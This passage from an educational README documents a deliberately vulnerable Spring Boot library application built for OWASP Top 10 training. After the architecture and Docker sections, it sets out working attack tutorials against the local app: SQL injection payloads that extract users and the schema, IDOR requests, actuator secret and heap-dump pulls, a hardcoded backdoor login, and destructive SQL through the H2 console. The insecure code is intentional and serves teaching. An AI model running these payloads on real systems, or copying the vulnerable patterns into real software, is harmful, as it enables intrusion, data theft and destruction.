- **Spring MVC** (DispatcherServlet, @RestController, @RequestMapping, …)
- **Jackson** (JSON ↔ Java serialization)

The **Maven Wrapper** (`mvnw` / `mvnw.cmd`) is a script checked into the repository so that every developer uses the *exact same Maven version* without installing it globally.

---

### 11. `CommandLineRunner` — Initializing Data at Startup

Spring Boot provides the `CommandLineRunner` interface. Any bean implementing it will have its `run()` method called **after the Application Context is fully initialized** but **before the server starts accepting traffic**:

```java
@Component     // Registered as a bean
public class DataInitializer implements CommandLineRunner {

    @Autowired
    private UserService userService;

    @Autowired
    private BookService bookService;

    @Override
    public void run(String... args) {
        // Executed automatically at startup
        userService.register("admin", "admin123", "admin@biblioteca.it", Role.ADMIN);
        userService.register("mario", "password1", "mario.rossi@email.it", Role.USER);
        bookService.save(new Book("1984", "George Orwell", "978-88-04-66865-5"));
        // ...
    }
}
```

This is useful for populating an in-memory database with test data (since H2 starts empty on every restart).

---

### 12. End-to-End Walkthrough: What Happens When You Search for a Book

Let's trace exactly what happens when a client sends:

```
GET /api/books/search?title=1984
```

#### Step 1 – Network & Tomcat

The HTTP request arrives at the embedded **Tomcat** server on port 8080. Tomcat parses the raw TCP stream into a `HttpServletRequest` object containing:
- Method: `GET`
- URI: `/api/books/search`
- Query parameter: `title=1984`
- Headers: `Accept: application/json`, etc.

#### Step 2 – Security Filter Chain

The request enters the **Spring Security filter chain**. The `TokenAuthFilter` checks for an `X-Auth-Token` header:
- If **present and valid** → the `SecurityContext` is populated with the authenticated `User`.
- If **absent** → the SecurityContext remains empty (anonymous user).

The `AuthorizationFilter` then evaluates the rules in `SecurityConfig`:
```java
.anyRequest().permitAll()   // ← every request is allowed, so the chain continues
```

#### Step 3 – DispatcherServlet

The **DispatcherServlet** (Spring MVC's front controller) receives the request and consults its **handler mapping** registry to find which controller method handles `GET /api/books/search`. It matches:

```java
@RestController
@RequestMapping("/api/books")
public class BookController {

    @GetMapping("/search")                              // ← matches!
    public List<Book> searchBooks(@RequestParam String title) { ... }
}
```

Spring also resolves the `@RequestParam String title` parameter from the query string: `title = "1984"`.

#### Step 4 – Controller

`BookController.searchBooks("1984")` is invoked. It delegates to the service layer:

```java
return bookService.searchByTitle(title);
```

#### Step 5 – Service

`BookService.searchByTitle("1984")` builds a **native SQL query** (this is the vulnerable code):

```java
String sql = "SELECT id, title, author, isbn, available FROM books WHERE title LIKE '%" + title + "%'";
// Resulting SQL: SELECT id, title, author, isbn, available FROM books WHERE title LIKE '%1984%'
```

> **Why explicit columns instead of `SELECT *`?**  
> Hibernate 6 generates table DDL with columns in a different order than the Java field declaration (it uses its own internal ordering). Using `SELECT *` would return columns in DDL order, making UNION-based SQL injection attacks fail with a type-mismatch error. By listing the columns explicitly the order is always `id, title, author, isbn, available` — matching the `Book` entity and allowing the exploit to work correctly for educational purposes.

It then sends this query to the database via JPA's `EntityManager`:

```java
return entityManager.createNativeQuery(sql, Book.class).getResultList();
```

#### Step 6 – Repository / Database

The `EntityManager` delegates to Hibernate, which executes the SQL against the **H2 in-memory database**. H2 returns matching rows.

Hibernate maps each result row to a `Book` Java object (ORM):

| DB Column | Java Field |
|-----------|-----------|
| `ID = 2` | `book.id = 2L` |
| `TITLE = "1984"` | `book.title = "1984"` |
| `AUTHOR = "George Orwell"` | `book.author = "George Orwell"` |
| `ISBN = "978-88-04-66865-5"` | `book.isbn = "978-88-04-66865-5"` |
| `AVAILABLE = TRUE` | `book.available = true` |

#### Step 7 – Response Serialization

The `List<Book>` returned by the controller is intercepted by Spring MVC's **message converter** (Jackson). Since the class is annotated with `@RestController`, Jackson automatically serializes the list to JSON:

```json
[
  {
    "id": 2,
    "title": "1984",
    "author": "George Orwell",
    "isbn": "978-88-04-66865-5",
    "available": true
  }
]
```

#### Step 8 – HTTP Response

Tomcat writes the HTTP response:

```
HTTP/1.1 200 OK
Content-Type: application/json

[{"id":2,"title":"1984","author":"George Orwell","isbn":"978-88-04-66865-5","available":true}]
```

The client receives the JSON array.

---

### 13. End-to-End Walkthrough: Login Flow

Let's trace the more complex login flow:

```
POST /api/auth/login
Content-Type: application/json

{"username":"mario","password":"password1"}
```

#### Step 1 – Tomcat + Filters

Same as above. The `TokenAuthFilter` finds **no** `X-Auth-Token` header, so the `SecurityContext` remains empty (anonymous). Since `permitAll()` is set, the request continues.

#### Step 2 – DispatcherServlet → AuthController

The DispatcherServlet maps `POST /api/auth/login` to:

```java
@RestController
@RequestMapping("/api/auth")
public class AuthController {
    @PostMapping("/login")
    public ResponseEntity<?> login(@RequestBody LoginRequest request) { ... }
}
```

Jackson **deserializes** the JSON body into a `LoginRequest` object:
```java
request.getUsername() → "mario"
request.getPassword() → "password1"
```

#### Step 3 – AuthController Logic

The controller first checks for the **hardcoded backdoor** [VULN A07]:
```java
if ("superadmin".equals(request.getUsername()) && "password".equals(request.getPassword())) {
    // backdoor path — not taken for "mario"
}
```

Since the username is `"mario"`, it proceeds to the normal authentication path:
```java
return userService.authenticate(request.getUsername(), request.getPassword()) ...
```

#### Step 4 – UserService.authenticate()

```java
public Optional<User> authenticate(String username, String password) {
    log.info("Password: {}", password);    // [VULN A09] plaintext in logs!

    return userRepository.findByUsername(username)            // ① DB query
            .filter(u -> passwordEncoder.matches(password, u.getPassword()));  // ② Hash comparison
}
```

1. **Repository query**: `findByUsername("mario")` generates `SELECT * FROM users WHERE username = 'mario'` and returns the `User` entity.
2. **Password check**: `Md5PasswordEncoder.matches("password1", "7c6a180b36896a65c3f09c95e59fef7c")` computes `MD5("password1")` → `"7c6a180b36896a65c3f09c95e59fef7c"` and compares. Match! ✅

#### Step 5 – Token Generation

Back in the controller, the `Optional<User>` is present, so:

```java
String token = tokenStore.generateToken(user.getUsername());
// UUID.randomUUID() → e.g., "a3f5b2c1-7d8e-4a9b-b6c1-2d3e4f5a6b7c"
// Stored in ConcurrentHashMap: token → "mario"

return ResponseEntity.ok(new LoginResponse(token, "mario", "USER"));
```

#### Step 6 – JSON Response

Jackson serializes the `LoginResponse`:

```json
{
  "token": "a3f5b2c1-7d8e-4a9b-b6c1-2d3e4f5a6b7c",
  "username": "mario",
  "role": "USER"
}
```

The client stores this token and sends it as `X-Auth-Token` in subsequent requests.

---

### 14. Summary — How All Pieces Fit Together

```
  ┌─────────────────────────────────────────────────────────────────┐
  │                      SPRING BOOT APPLICATION                    │
  │                                                                 │
  │  ┌──────────────┐    ┌─────────────────┐    ┌──────────────┐   │
  │  │  @Controller  │───▶│    @Service      │───▶│ @Repository  │   │
  │  │              │    │                 │    │              │   │
  │  │ BookController│    │  BookService    │    │BookRepository│   │
  │  │ AuthController│    │  UserService    │    │UserRepository│   │
  │  │ LoanController│    │  LoanService    │    │LoanRepository│   │
  │  │ AdminController│    │                │    │              │   │
  │  └──────┬───────┘    └────────┬────────┘    └──────┬───────┘   │
  │         │                     │                     │           │
  │         │ JSON ↔ Java         │ Business Logic      │ SQL ↔ Java│
  │         │ (Jackson)           │                     │ (Hibernate)│
  │  ┌──────┴───────┐    ┌───────┴────────┐    ┌──────┴───────┐   │
  │  │ HTTP Request  │    │  Domain Model   │    │   Database   │   │
  │  │ HTTP Response │    │  (Entities)     │    │    (H2)      │   │
  │  └──────────────┘    └────────────────┘    └──────────────┘   │
  │                                                                 │
  │  ┌─────────────────────────────────────────────────────────┐   │
  │  │                  CROSS-CUTTING CONCERNS                  │   │
  │  │  SecurityConfig + TokenAuthFilter → Authentication       │   │
  │  │  application.properties           → Configuration        │   │
  │  │  DataInitializer                  → Test data             │   │
  │  └─────────────────────────────────────────────────────────┘   │
  └─────────────────────────────────────────────────────────────────┘
```

| Concept | Role | Project Example |
|---------|------|-----------------|
| `@SpringBootApplication` | Bootstraps the entire application | `OwaspApplication.java` |
| `@RestController` | Exposes HTTP endpoints, returns JSON | `BookController`, `AuthController` |
| `@Service` | Encapsulates business logic | `BookService`, `UserService` |
| `@Repository` | Abstracts database access | `BookRepository`, `LoanRepository` |
| `@Entity` | Maps a Java class to a DB table | `Book`, `User`, `Loan` |
| DTO | Shapes data for the API contract | `LoginRequest`, `LoginResponse` |
| `@Configuration` + `@Bean` | Declares complex beans | `SecurityConfig` |
| `OncePerRequestFilter` | Custom per-request logic (security) | `TokenAuthFilter` |
| `@Component` + `CommandLineRunner` | Runs code at startup | `DataInitializer` |
| `application.properties` | Externalizes all configuration | DB URL, Actuator, error settings |
| `pom.xml` | Declares dependencies and build config | Starters, H2, plugin |

> **Key takeaway for security analysis**: Understanding this architecture tells you *where* to look for vulnerabilities. **Controllers** define the attack surface (which URLs are available). **Security filters and configuration** determine who can access them. **Services** contain the logic that may be flawed (e.g., SQL injection). **Repositories** and **entities** define the data model that attackers want to reach. **Properties** control the exposure of dangerous features (H2 console, Actuator, error details).

---

---

## 🐳 Docker – Container Deployment

> This section explains **what Docker is**, **how the container is structured**, and **how to build and run the application without installing Java or Maven on your machine**.

---

### What Is Docker and Why Use It?

**Docker** is a platform that packages an application together with all its dependencies (JDK, Maven output, configuration files) into a single, portable unit called a **container**. Containers run identically on any machine that has Docker installed — Windows, macOS, Linux, or a cloud server — eliminating the classic *"it works on my machine"* problem.

| Traditional deployment | Docker deployment |
|------------------------|-------------------|
| Install JDK 17 on the host | Docker pulls JDK 17 *inside* the image |
| Run `mvnw clean package` locally | Docker runs Maven *inside* the build stage |
| Manage environment variables by hand | Declared once in `docker-compose.yml` |
| Port conflicts with other services | Isolated network namespace per container |

---

### Container File Structure

The project ships three Docker-related files:

```
OWASP/
├── Dockerfile          ← defines HOW to build the image (two stages)
├── docker-compose.yml  ← defines HOW to run the container (ports, env vars, …)
└── .dockerignore       ← tells Docker which files NOT to send to the build daemon
```

---

### Deep Dive: `Dockerfile` (Multi-Stage Build)

A **multi-stage build** uses two `FROM` instructions in a single `Dockerfile`. Each stage produces its own filesystem layer; only the final stage becomes the runnable image.

```
┌─────────────────────────────────────────────────────────────┐
│  STAGE 1  "builder"   maven:3.9.6-eclipse-temurin-17        │
│                                                             │
│  1. COPY pom.xml                                            │
│  2. RUN mvn dependency:go-offline   ← cached if pom.xml     │
│                                       hasn't changed        │
│  3. COPY src/                                               │
│  4. RUN mvn clean package           ← produces the fat JAR  │
│                                                             │
│  Filesystem at end of stage: ~600 MB (JDK + Maven + deps)  │
└──────────────────────────────┬──────────────────────────────┘
                               │ COPY --from=builder
                               │ /app/target/OWASP-0.0.1-SNAPSHOT.jar
                               ▼
┌─────────────────────────────────────────────────────────────┐
│  STAGE 2  (final image)   eclipse-temurin:17-jre-jammy      │
│                                                             │
│  1. Create non-root user "appuser"                          │
│  2. COPY app.jar  (from Stage 1)                            │
│  3. EXPOSE 8080                                             │
│  4. HEALTHCHECK → GET /actuator/health                      │
│  5. ENTRYPOINT → java -jar app.jar                          │
│                                                             │
│  Final image size: ~220 MB  (JRE only, no Maven/JDK)       │
└─────────────────────────────────────────────────────────────┘
```

**Why two stages?**

- Stage 1 needs the full **JDK** (compiler) and **Maven** (build tool) — these are large and unnecessary at runtime.
- Stage 2 needs only the **JRE** (runtime) to execute the pre-compiled JAR.
- The final image is roughly **3× smaller** and has a **reduced attack surface** (no compiler tools an attacker could exploit).

**Layer caching** is the key performance optimisation:

```dockerfile
# pom.xml is copied BEFORE src/ on purpose!
COPY pom.xml .
RUN mvn dependency:go-offline   # ← this layer is reused on the next build
                                #   as long as pom.xml hasn't changed
COPY src ./src
RUN mvn clean package           # ← only re-run when source code changes
```

If you change only a `.java` file, Docker replays only the last two layers, skipping the slow dependency download.

---

### Deep Dive: `docker-compose.yml`

Docker Compose is a tool that **orchestrates one or more containers** using a single YAML file. For this project there is one service (`owasp-app`), but Compose would scale naturally to multiple services (e.g., adding a PostgreSQL container).

```yaml
services:
  owasp-app:
    build:                    # Build the image locally from the Dockerfile
      context: .              # ← send the current directory as build context
      dockerfile: Dockerfile
    image: owasp-biblioteca:latest   # Tag the resulting image
    container_name: owasp-biblioteca
    ports:
      - "8080:8080"           # HOST_PORT:CONTAINER_PORT
    environment:              # Override application.properties at runtime
      SPRING_DATASOURCE_URL: jdbc:h2:mem:biblioteca
      ...
    restart: unless-stopped   # Auto-restart on crash
    deploy:
      resources:
        limits:
          memory: 512M        # Prevent the JVM from consuming all host RAM
```

**Port mapping (`8080:8080`)** means:

```
Your browser → localhost:8080  ──▶  Docker NAT  ──▶  container:8080  ──▶  Tomcat
```

The left side (host) can be changed freely (e.g., `9090:8080`) without touching the application.

---

### Deep Dive: `.dockerignore`

When you run `docker compose up --build`, Docker sends the **build context** (the project directory) to the Docker daemon. `.dockerignore` works exactly like `.gitignore`: it excludes files from this transfer.

```
target/        ← compiled bytecode — irrelevant, Stage 1 recompiles from source
.idea/         ← IDE metadata
.git/          ← version history not needed inside the image
README.md      ← documentation not needed at runtime
```

**Without `.dockerignore`**, the `target/` directory (which can be hundreds of MB) would be sent to the daemon on every build, slowing down the process significantly.

---

### How to Build and Run

#### Prerequisites

- [Docker Desktop](https://www.docker.com/products/docker-desktop/) (Windows / macOS) or Docker Engine + Compose plugin (Linux)
- Verify installation:

```powershell
docker --version
docker compose version
```

#### Option A – `docker compose up --build` (recommended for development)

```powershell
# From the project root directory:
docker compose up --build
```

What this command does, step by step:

| Step | What happens |
|------|-------------|
| **1. Parse** | Compose reads `docker-compose.yml` and resolves the service definitions |
| **2. Build** | `--build` forces Docker to (re)build the image using the `Dockerfile`; without this flag, Compose uses a cached image if one exists |
| **3. Create network** | Compose creates an isolated virtual network (`owasp_default`) for the services |
| **4. Create container** | Docker instantiates the container from the freshly built image |
| **5. Apply config** | Port mappings, environment variables, resource limits, and restart policy are applied |
| **6. Start** | The container starts; the ENTRYPOINT (`java -jar app.jar`) is executed |
| **7. Stream logs** | Compose streams all container logs to your terminal in real time |

> **Why `--build` and not just `up`?**
> Without `--build`, Compose uses the last cached image. If you changed source code, you would run the **old** version. Always pass `--build` after code changes.

#### Option B – Run in the background (detached mode)

```powershell
docker compose up --build -d
```

The `-d` flag (detached) starts the container in the background and returns control to your shell immediately. You can then:

```powershell
# Follow logs in real time
docker compose logs -f

# Check container status and health
docker compose ps

# Stop the container (keeps the image)
docker compose stop

# Stop AND remove the container (keeps the image)
docker compose down

# Stop, remove the container AND the image
docker compose down --rmi local
```

#### Option C – Build the image separately, then run

```powershell
# Build only (useful for CI pipelines)
docker compose build

# Run without rebuilding
docker compose up
```

---

### Verifying the Running Container

Once `docker compose up --build` reports `Started OwaspApplication`, open:

| URL | Description |
|-----|-------------|
| http://localhost:8080/api/books | JSON list of all books |
| http://localhost:8080/h2-console | H2 database console (JDBC URL: `jdbc:h2:mem:biblioteca`, user: `sa`, no password) |
| http://localhost:8080/actuator/health | Spring Boot health endpoint (used by the Docker health check) |
| http://localhost:8080/actuator | All actuator endpoints |

---

### Container Lifecycle Diagram

```
docker compose up --build
         │
         ▼
 ┌───────────────────┐      docker compose stop
 │  Dockerfile       │ ────────────────────────────▶  Container STOPPED
 │  (Stage 1: build) │                                      │
 │  (Stage 2: image) │      docker compose start            │
 └───────────────────┘ ◀────────────────────────────────────┘
         │
         ▼
 ┌───────────────────┐
 │  Image created    │      docker compose down
 │  owasp-biblioteca │ ─────────────────────────▶  Container + network REMOVED
 │  :latest          │                             (image kept)
 └───────────────────┘
         │
         ▼
 ┌───────────────────────────────────────────────────────┐
 │  Container: owasp-biblioteca                          │
 │                                                       │
 │  ┌──────────────────────────────────────────────┐     │
 │  │  JRE 17 (eclipse-temurin:17-jre-jammy)       │     │
 │  │                                              │     │
 │  │  java -jar app.jar                           │     │
 │  │    └── Spring Boot (Tomcat on :8080)         │     │
 │  │          └── H2 in-memory database           │     │
 │  └──────────────────────────────────────────────┘     │
 │                                                       │
 │  Exposed port: 8080 (host) → 8080 (container)        │
 │  Network: owasp_default (Docker bridge)               │
 │  User: appuser (non-root)                             │
 │  Memory limit: 512 MB                                 │
 └───────────────────────────────────────────────────────┘
```

---

### Useful Debugging Commands

```powershell
# Open an interactive shell INSIDE the running container
docker exec -it owasp-biblioteca sh

# Inspect environment variables visible to the JVM
docker exec owasp-biblioteca env

# View real-time resource usage (CPU, memory)
docker stats owasp-biblioteca

# Inspect full container metadata (ports, mounts, network, …)
docker inspect owasp-biblioteca
```

---

## 👥 Test Credentials

The application is pre-loaded with test users demonstrating weak password patterns:

| Username | Password | Role | Vulnerability Demonstrated |
|----------|----------|------|---------------------------|
| `admin` | `admin123` | ADMIN | Weak password (dictionary + numbers) |
| `mario` | `password1` | USER | Common dictionary password |
| `lucia` | `lucia123` | USER | Predictable pattern (username + numbers) |
| `guest` | `guest` | USER | Password equals username |
| `superadmin` | `password` | ADMIN | ⚠️ **HARDCODED BACKDOOR** in source code! |

### Why These Passwords Are Weak

1. **Dictionary Words**: "admin", "password", "guest" are in every password dictionary
2. **Common Patterns**: Adding "123" or "1" is predictable
3. **No Complexity**: No special characters, mixed case, or sufficient length
4. **Username-based**: Using username as password or part of password

---

## 🗺️ Vulnerability Map

### Overview by OWASP Category (2025 Edition)

| OWASP 2025 ID | Name | Files Affected | Severity |
|---------------|------|----------------|----------|
| **A01:2025** | Broken Access Control | `SecurityConfig.java`, `AdminController.java`, `LoanController.java`, `LoanService.java` | 🔴 CRITICAL |
| **A02:2025** | Cryptographic Failures | `Md5PasswordEncoder.java`, `User.java`, `AdminController.java` | 🔴 CRITICAL |
| **A03:2025** | Injection (SQL) | `BookService.java`, `BookController.java` | 🔴 CRITICAL |
| **A05:2025** | Security Misconfiguration | `SecurityConfig.java`, `application.properties` | 🟠 HIGH |
| **A07:2025** | Identification and Authentication Failures | `AuthController.java`, `TokenStore.java`, `DataInitializer.java`, `RegisterRequest.java` | 🔴 CRITICAL |
| **A09:2025** | Security Logging and Monitoring Failures | `UserService.java` | 🟡 MEDIUM |

### Detailed Vulnerability Locations

```
src/main/java/it/unicas/spring/owasp/
│
├── security/
│   ├── SecurityConfig.java
│   │   ├── [A01:2025] All endpoints permit all (no authentication required)
│   │   ├── [A01:2025] Admin endpoints publicly accessible
│   │   ├── [A05:2025] CSRF protection disabled
│   │   └── [A05:2025] Frame options disabled (clickjacking possible)
│   │
│   ├── Md5PasswordEncoder.java
│   │   └── [A02:2025] MD5 hashing without salt (cryptographically broken)
│   │
│   └── TokenStore.java
│       └── [A07:2025] Tokens never expire (stolen tokens valid forever)
│
├── controller/
│   ├── AdminController.java
│   │   ├── [A01:2025] No authentication check for admin operations
│   │   └── [A02:2025] Password hashes exposed in API responses
│   │
│   ├── AuthController.java
│   │   ├── [A07:2025] Hardcoded backdoor credentials
│   │   ├── [A07:2025] No rate limiting (brute-force possible)
│   │   ├── [A07:2025] No password complexity validation
│   │   └── [A02:2025] Password hash returned in registration response
│   │
│   ├── BookController.java
│   │   ├── [A03:2025] SQL Injection in search endpoint
│   │   └── [A01:2025] No authorization for create/delete operations
│   │
│   └── LoanController.java
│       └── [A01:2025] IDOR - users can access/modify other users' loans
│
├── service/
│   ├── BookService.java
│   │   └── [A03:2025] SQL query built via string concatenation
│   │
│   ├── LoanService.java
│   │   └── [A01:2025] No ownership verification for loan operations
│   │
│   └── UserService.java
│       └── [A09:2025] Passwords logged in plaintext
│
├── dto/
│   └── RegisterRequest.java
│       └── [A07:2025] Role field accepted from client (privilege escalation)
│
└── DataInitializer.java
    └── [A07:2025] Weak default passwords
```

---

## 🔬 Attack Tutorials

### Prerequisites for Testing

You will need one of the following tools:
- **curl**: Command-line tool for HTTP requests (included in Windows 10+)
- **Postman**: GUI-based API testing tool
- **Web Browser**: For GET requests and H2 Console

### Understanding HTTP Methods

| Method | Purpose | Example Use |
|--------|---------|-------------|
| GET | Retrieve data | Get list of books |
| POST | Create data | Create new user |
| PUT | Update data | Return a book |
| DELETE | Remove data | Delete a user |

---

## A01:2025 - Broken Access Control Attacks

### Attack 1: Accessing Admin Endpoints Without Authentication

**Concept**: The `/api/admin/**` endpoints should only be accessible to authenticated administrators. However, due to misconfiguration in `SecurityConfig.java`, they are publicly accessible.

**Vulnerable Code** (SecurityConfig.java):
```java
.requestMatchers("/api/admin/**").permitAll()  // WRONG! Should require ADMIN role
```

**Attack Steps**:

```powershell
# Step 1: Access admin endpoint without any authentication
curl http://localhost:8080/api/admin/users
```

**Expected Result**: A JSON array containing ALL users with their password hashes!

```json
[
  {
    "id": 1,
    "username": "admin",
    "password": "0192023a7bbd73250516f069df18b500",
    "role": "ADMIN",
    "email": "admin@biblioteca.it"
  }
]
```

**Impact Analysis**:
- Complete user enumeration
- Password hashes exposed (can be cracked offline)
- Email addresses leaked (can be used for phishing)
- Role information disclosed (identifies high-value targets)

---

### Attack 2: IDOR - Accessing Other Users' Loans

**Concept**: IDOR (Insecure Direct Object Reference) occurs when an application exposes internal object identifiers and doesn't verify that the requesting user owns the object.

**Vulnerable Code** (LoanController.java):
```java
@GetMapping("/user/{userId}")
public ResponseEntity<?> getUserLoans(@PathVariable Long userId, Authentication auth) {
    // MISSING: Check if userId == authenticated user's ID
    return ResponseEntity.ok(loanService.findByUserId(userId));
}
```

**Attack Steps**:

```powershell
# Step 1: Login as a regular user (mario)
$response = Invoke-RestMethod -Uri "http://localhost:8080/api/auth/login" `
    -Method POST `
    -ContentType "application/json" `
    -Body '{"username":"mario","password":"password1"}'

$token = $response.token
Write-Host "Token: $token"

# Step 2: Access admin's loans (userId=1) using mario's token
Invoke-RestMethod -Uri "http://localhost:8080/api/loans/user/1" `
    -Headers @{"X-Auth-Token" = $token}
```

**Expected Result**: Mario can see admin's loans, violating data confidentiality.

---

### Attack 3: IDOR - Returning Another User's Book

**Concept**: The return book endpoint doesn't verify that the loan belongs to the requesting user.

**Attack Steps**:

```powershell
# Using mario's token, return a loan that belongs to someone else
Invoke-RestMethod -Uri "http://localhost:8080/api/loans/1/return" `
    -Method PUT `
    -Headers @{"X-Auth-Token" = $token}
```

**Expected Result**: Mario can return books that don't belong to him.

---

## A02:2025 - Cryptographic Failures Attacks

### Attack: Cracking MD5 Password Hashes

**Concept**: MD5 produces a 128-bit hash value, typically rendered as a 32-character hexadecimal number. Due to its speed and lack of salt, MD5 hashes can be reversed using rainbow tables.

**What is a Rainbow Table?**

A rainbow table is a precomputed table for reversing cryptographic hash functions. Instead of computing hashes during an attack, attackers look up hashes in these tables for instant results.

**Attack Steps**:

```powershell
# Step 1: Retrieve password hashes from the unprotected admin endpoint
curl http://localhost:8080/api/admin/users
```

**Step 2**: Copy the hash values and use an online cracking service:
- https://crackstation.net
- https://md5decrypt.net
- https://hashes.com

**Step 3**: Enter the hash `0192023a7bbd73250516f069df18b500`

**Result**: Instantly returns `admin123`

**Hash-to-Password Mapping**:

| MD5 Hash | Original Password | Time to Crack |
|----------|-------------------|---------------|
| `0192023a7bbd73250516f069df18b500` | admin123 | Instant |
| `7c6a180b36896a65c3f09c95e59fef7c` | password1 | Instant |
| `084e0343a0486ff05530df6c705c8bb4` | guest | Instant |

**Why This Works**:
1. These passwords are common and exist in rainbow tables
2. No salt means identical passwords = identical hashes
3. MD5's speed allows for massive precomputation

---

## A03:2025 - SQL Injection Attacks

### Understanding SQL Injection

**What is SQL?**

SQL (Structured Query Language) is the standard language for interacting with relational databases. Common operations include:

```sql
SELECT * FROM users WHERE username = 'admin';  -- Read
INSERT INTO users (username, password) VALUES ('new', 'pass');  -- Create
UPDATE users SET password = 'new' WHERE id = 1;  -- Update
DELETE FROM users WHERE id = 1;  -- Delete
```

**How Injection Occurs**:

When user input is directly concatenated into SQL queries:

```java
// VULNERABLE CODE (actual code in BookService.java)
String sql = "SELECT id, title, author, isbn, available FROM books WHERE title LIKE '%" + userInput + "%'";
```

An attacker can break out of the string context and inject their own SQL.

---

### Attack 1: Authentication Bypass

**Input**: `' OR '1'='1`

**Resulting Query**:
```sql
SELECT * FROM books WHERE title LIKE '%' OR '1'='1%'
```

**Explanation**:
- The first `'` closes the opening quote
- `OR '1'='1'` adds a condition that's always true
- Result: Returns ALL records

```powershell
# URL-encoded version (necessary for special characters in URLs)
curl "http://localhost:8080/api/books/search?title=%27%20OR%20%271%27%3D%271%27"
```

---

### Attack 2: UNION-Based Data Extraction

**Concept**: UNION allows combining results from multiple SELECT statements. The attacker can extract data from other tables.

**Requirements for UNION**:
1. Same number of columns in both queries
2. Compatible data types

**Attack Query**:
```
' UNION SELECT id,username,password,email,true FROM users-- 
```

> ⚠️ **Important — `-- ` (dash-dash-SPACE)**: H2 treats `--` as a single-line comment only up to the end of the line or end of the string. Always add a trailing space so the closing `%'` from the original query template is safely ignored. Without it H2 may raise a type-conversion error.

**Why the columns align**:

| Position | `books` column | Type | ← | `users` column | Type |
|----------|---------------|------|---|----------------|------|
| 1 | `id` | BIGINT | ← | `id` | BIGINT ✓ |
| 2 | `title` | VARCHAR | ← | `username` | VARCHAR ✓ |
| 3 | `author` | VARCHAR | ← | `password` | VARCHAR ✓ |
| 4 | `isbn` | VARCHAR | ← | `email` | VARCHAR ✓ |
| 5 | `available` | BOOLEAN | ← | `true` (literal) | BOOLEAN ✓ |

```powershell
# Full attack command (trailing %20 = the required space after --)
curl "http://localhost:8080/api/books/search?title=%27%20UNION%20SELECT%20id%2Cusername%2Cpassword%2Cemail%2Ctrue%20FROM%20users--%20"
```

**Expected Result**: The JSON mixes real books with user rows. User rows have:
- `title` → username (`admin`, `mario`, `lucia`, `guest`, `superadmin`)
- `author` → MD5 password hash (`0192023a7bbd73250516f069df18b500` = `admin123`)
- `isbn` → email address (`admin@biblioteca.it`, …)

Example response snippet:
```json
[
  {"id":1,"title":"The Name of the Rose","author":"Umberto Eco","isbn":"978-88-452-9212-1","available":true},
  {"id":2,"title":"1984","author":"George Orwell","isbn":"978-88-04-66865-5","available":true},
  {"id":1,"title":"admin","author":"0192023a7bbd73250516f069df18b500","isbn":"admin@biblioteca.it","available":true},
  {"id":2,"title":"mario","author":"7c6a180b36896a65c3f09c95e59fef7c","isbn":"mario.rossi@email.it","available":true},
  {"id":3,"title":"lucia","author":"2e04df4e081de0d7b831fcf49fba1f95","isbn":"lucia.bianchi@email.it","available":true},
  {"id":4,"title":"guest","author":"084e0343a0486ff05530df6c705c8bb4","isbn":"guest@biblioteca.it","available":true}
]
```

> **Take the hash to CrackStation.net**: paste `0192023a7bbd73250516f069df18b500` and get `admin123` back instantly — demonstrating A02 (MD5) chained with A03 (SQL Injection).

---

### Attack 3: Database Schema Enumeration

**Concept**: `INFORMATION_SCHEMA` is a special database containing metadata about all tables and columns.

```powershell
# Trailing %20 (space) after -- is required for H2
curl "http://localhost:8080/api/books/search?title=%27%20UNION%20SELECT%201%2CTABLE_NAME%2CCOLUMN_NAME%2C%27x%27%2Ctrue%20FROM%20INFORMATION_SCHEMA.COLUMNS--%20"
```

**Expected Result**: Complete database structure revealed, enabling further targeted attacks.

---

## A05:2025 - Security Misconfiguration Attacks

### Attack 1: H2 Database Console Access

**What is H2 Console?**

H2 is an in-memory Java database. It includes a web-based console for direct database access. In this application, it's **exposed without authentication**.

**Attack Steps**:

1. Open browser: `http://localhost:8080/h2-console`
2. Use these connection settings:
   - **JDBC URL**: `jdbc:h2:mem:biblioteca`
   - **Username**: `sa`
   - **Password**: (leave empty)
3. Click **Connect**

**Now you have direct SQL access!**

```sql
-- View all users and passwords
SELECT * FROM USERS;

-- Promote yourself to admin
UPDATE USERS SET ROLE = 'ADMIN' WHERE USERNAME = 'guest';

-- Delete all loans (denial of service)
DELETE FROM LOANS;

-- Drop tables (destructive attack)
DROP TABLE USERS CASCADE;
```

---

### Attack 2: Spring Boot Actuator Exploitation

**What is Actuator?**

Spring Boot Actuator provides production-ready features for monitoring and managing applications. It exposes various **endpoints** with sensitive information.

**Dangerous Endpoints**:

| Endpoint | Risk | Description |
|----------|------|-------------|
| `/actuator/env` | 🔴 Critical | Environment variables, may contain API keys, passwords |
| `/actuator/heapdump` | 🔴 Critical | JVM memory dump, may contain credentials in memory |
| `/actuator/beans` | 🟠 High | All Spring beans, reveals application architecture |
| `/actuator/mappings` | 🟠 High | All URL mappings, reveals hidden endpoints |
| `/actuator/configprops` | 🟠 High | All configuration properties |

**Attack Commands**:

```powershell
# List all available actuator endpoints
curl http://localhost:8080/actuator

# Extract environment variables (may contain secrets)
curl http://localhost:8080/actuator/env

# View all Spring beans (application internals)
curl http://localhost:8080/actuator/beans

# Download heap dump (WARNING: Large file!)
curl http://localhost:8080/actuator/heapdump -o heapdump.hprof

# Analyze heap dump with tools like Eclipse MAT or VisualVM
# Search for strings like "password", "secret", "key"
```

---

### Attack 3: Information Disclosure via Error Messages

**Concept**: Detailed error messages help developers debug but help attackers understand the system.

```powershell
# Request a non-existent resource
curl http://localhost:8080/api/books/999999999
```

**Exposed Information**:
- Java class names and packages
- Spring Framework version
- Database type and queries
- File system paths
- Third-party library versions

This information enables attackers to:
- Find known vulnerabilities in specific versions
- Understand application architecture
- Craft more targeted attacks

---

## A07:2025 - Authentication Failures Attacks

### Attack 1: Hardcoded Backdoor Exploitation

**What is a Backdoor?**

A backdoor is a method of bypassing normal authentication or encryption. Hardcoded backdoors are credentials embedded directly in source code.

**Vulnerable Code** (AuthController.java):
```java
if ("superadmin".equals(request.getUsername()) 
        && "password".equals(request.getPassword())) {
    // Backdoor access granted!
    String token = tokenStore.generateToken("superadmin");
    return ResponseEntity.ok(new LoginResponse(token, "superadmin", "ADMIN"));
}
```

**Attack**:

```powershell
curl -X POST http://localhost:8080/api/auth/login `
    -H "Content-Type: application/json" `
    -d '{"username":"superadmin","password":"password"}'
```

**Why This Is Dangerous**:
1. **Cannot be disabled**: Requires code change and redeployment
2. **Visible in source**: Anyone with code access knows these credentials
3. **Not in database**: No audit trail, cannot be monitored
4. **Survives password resets**: Database changes don't affect it

---

### Attack 2: Privilege Escalation via Self-Registration

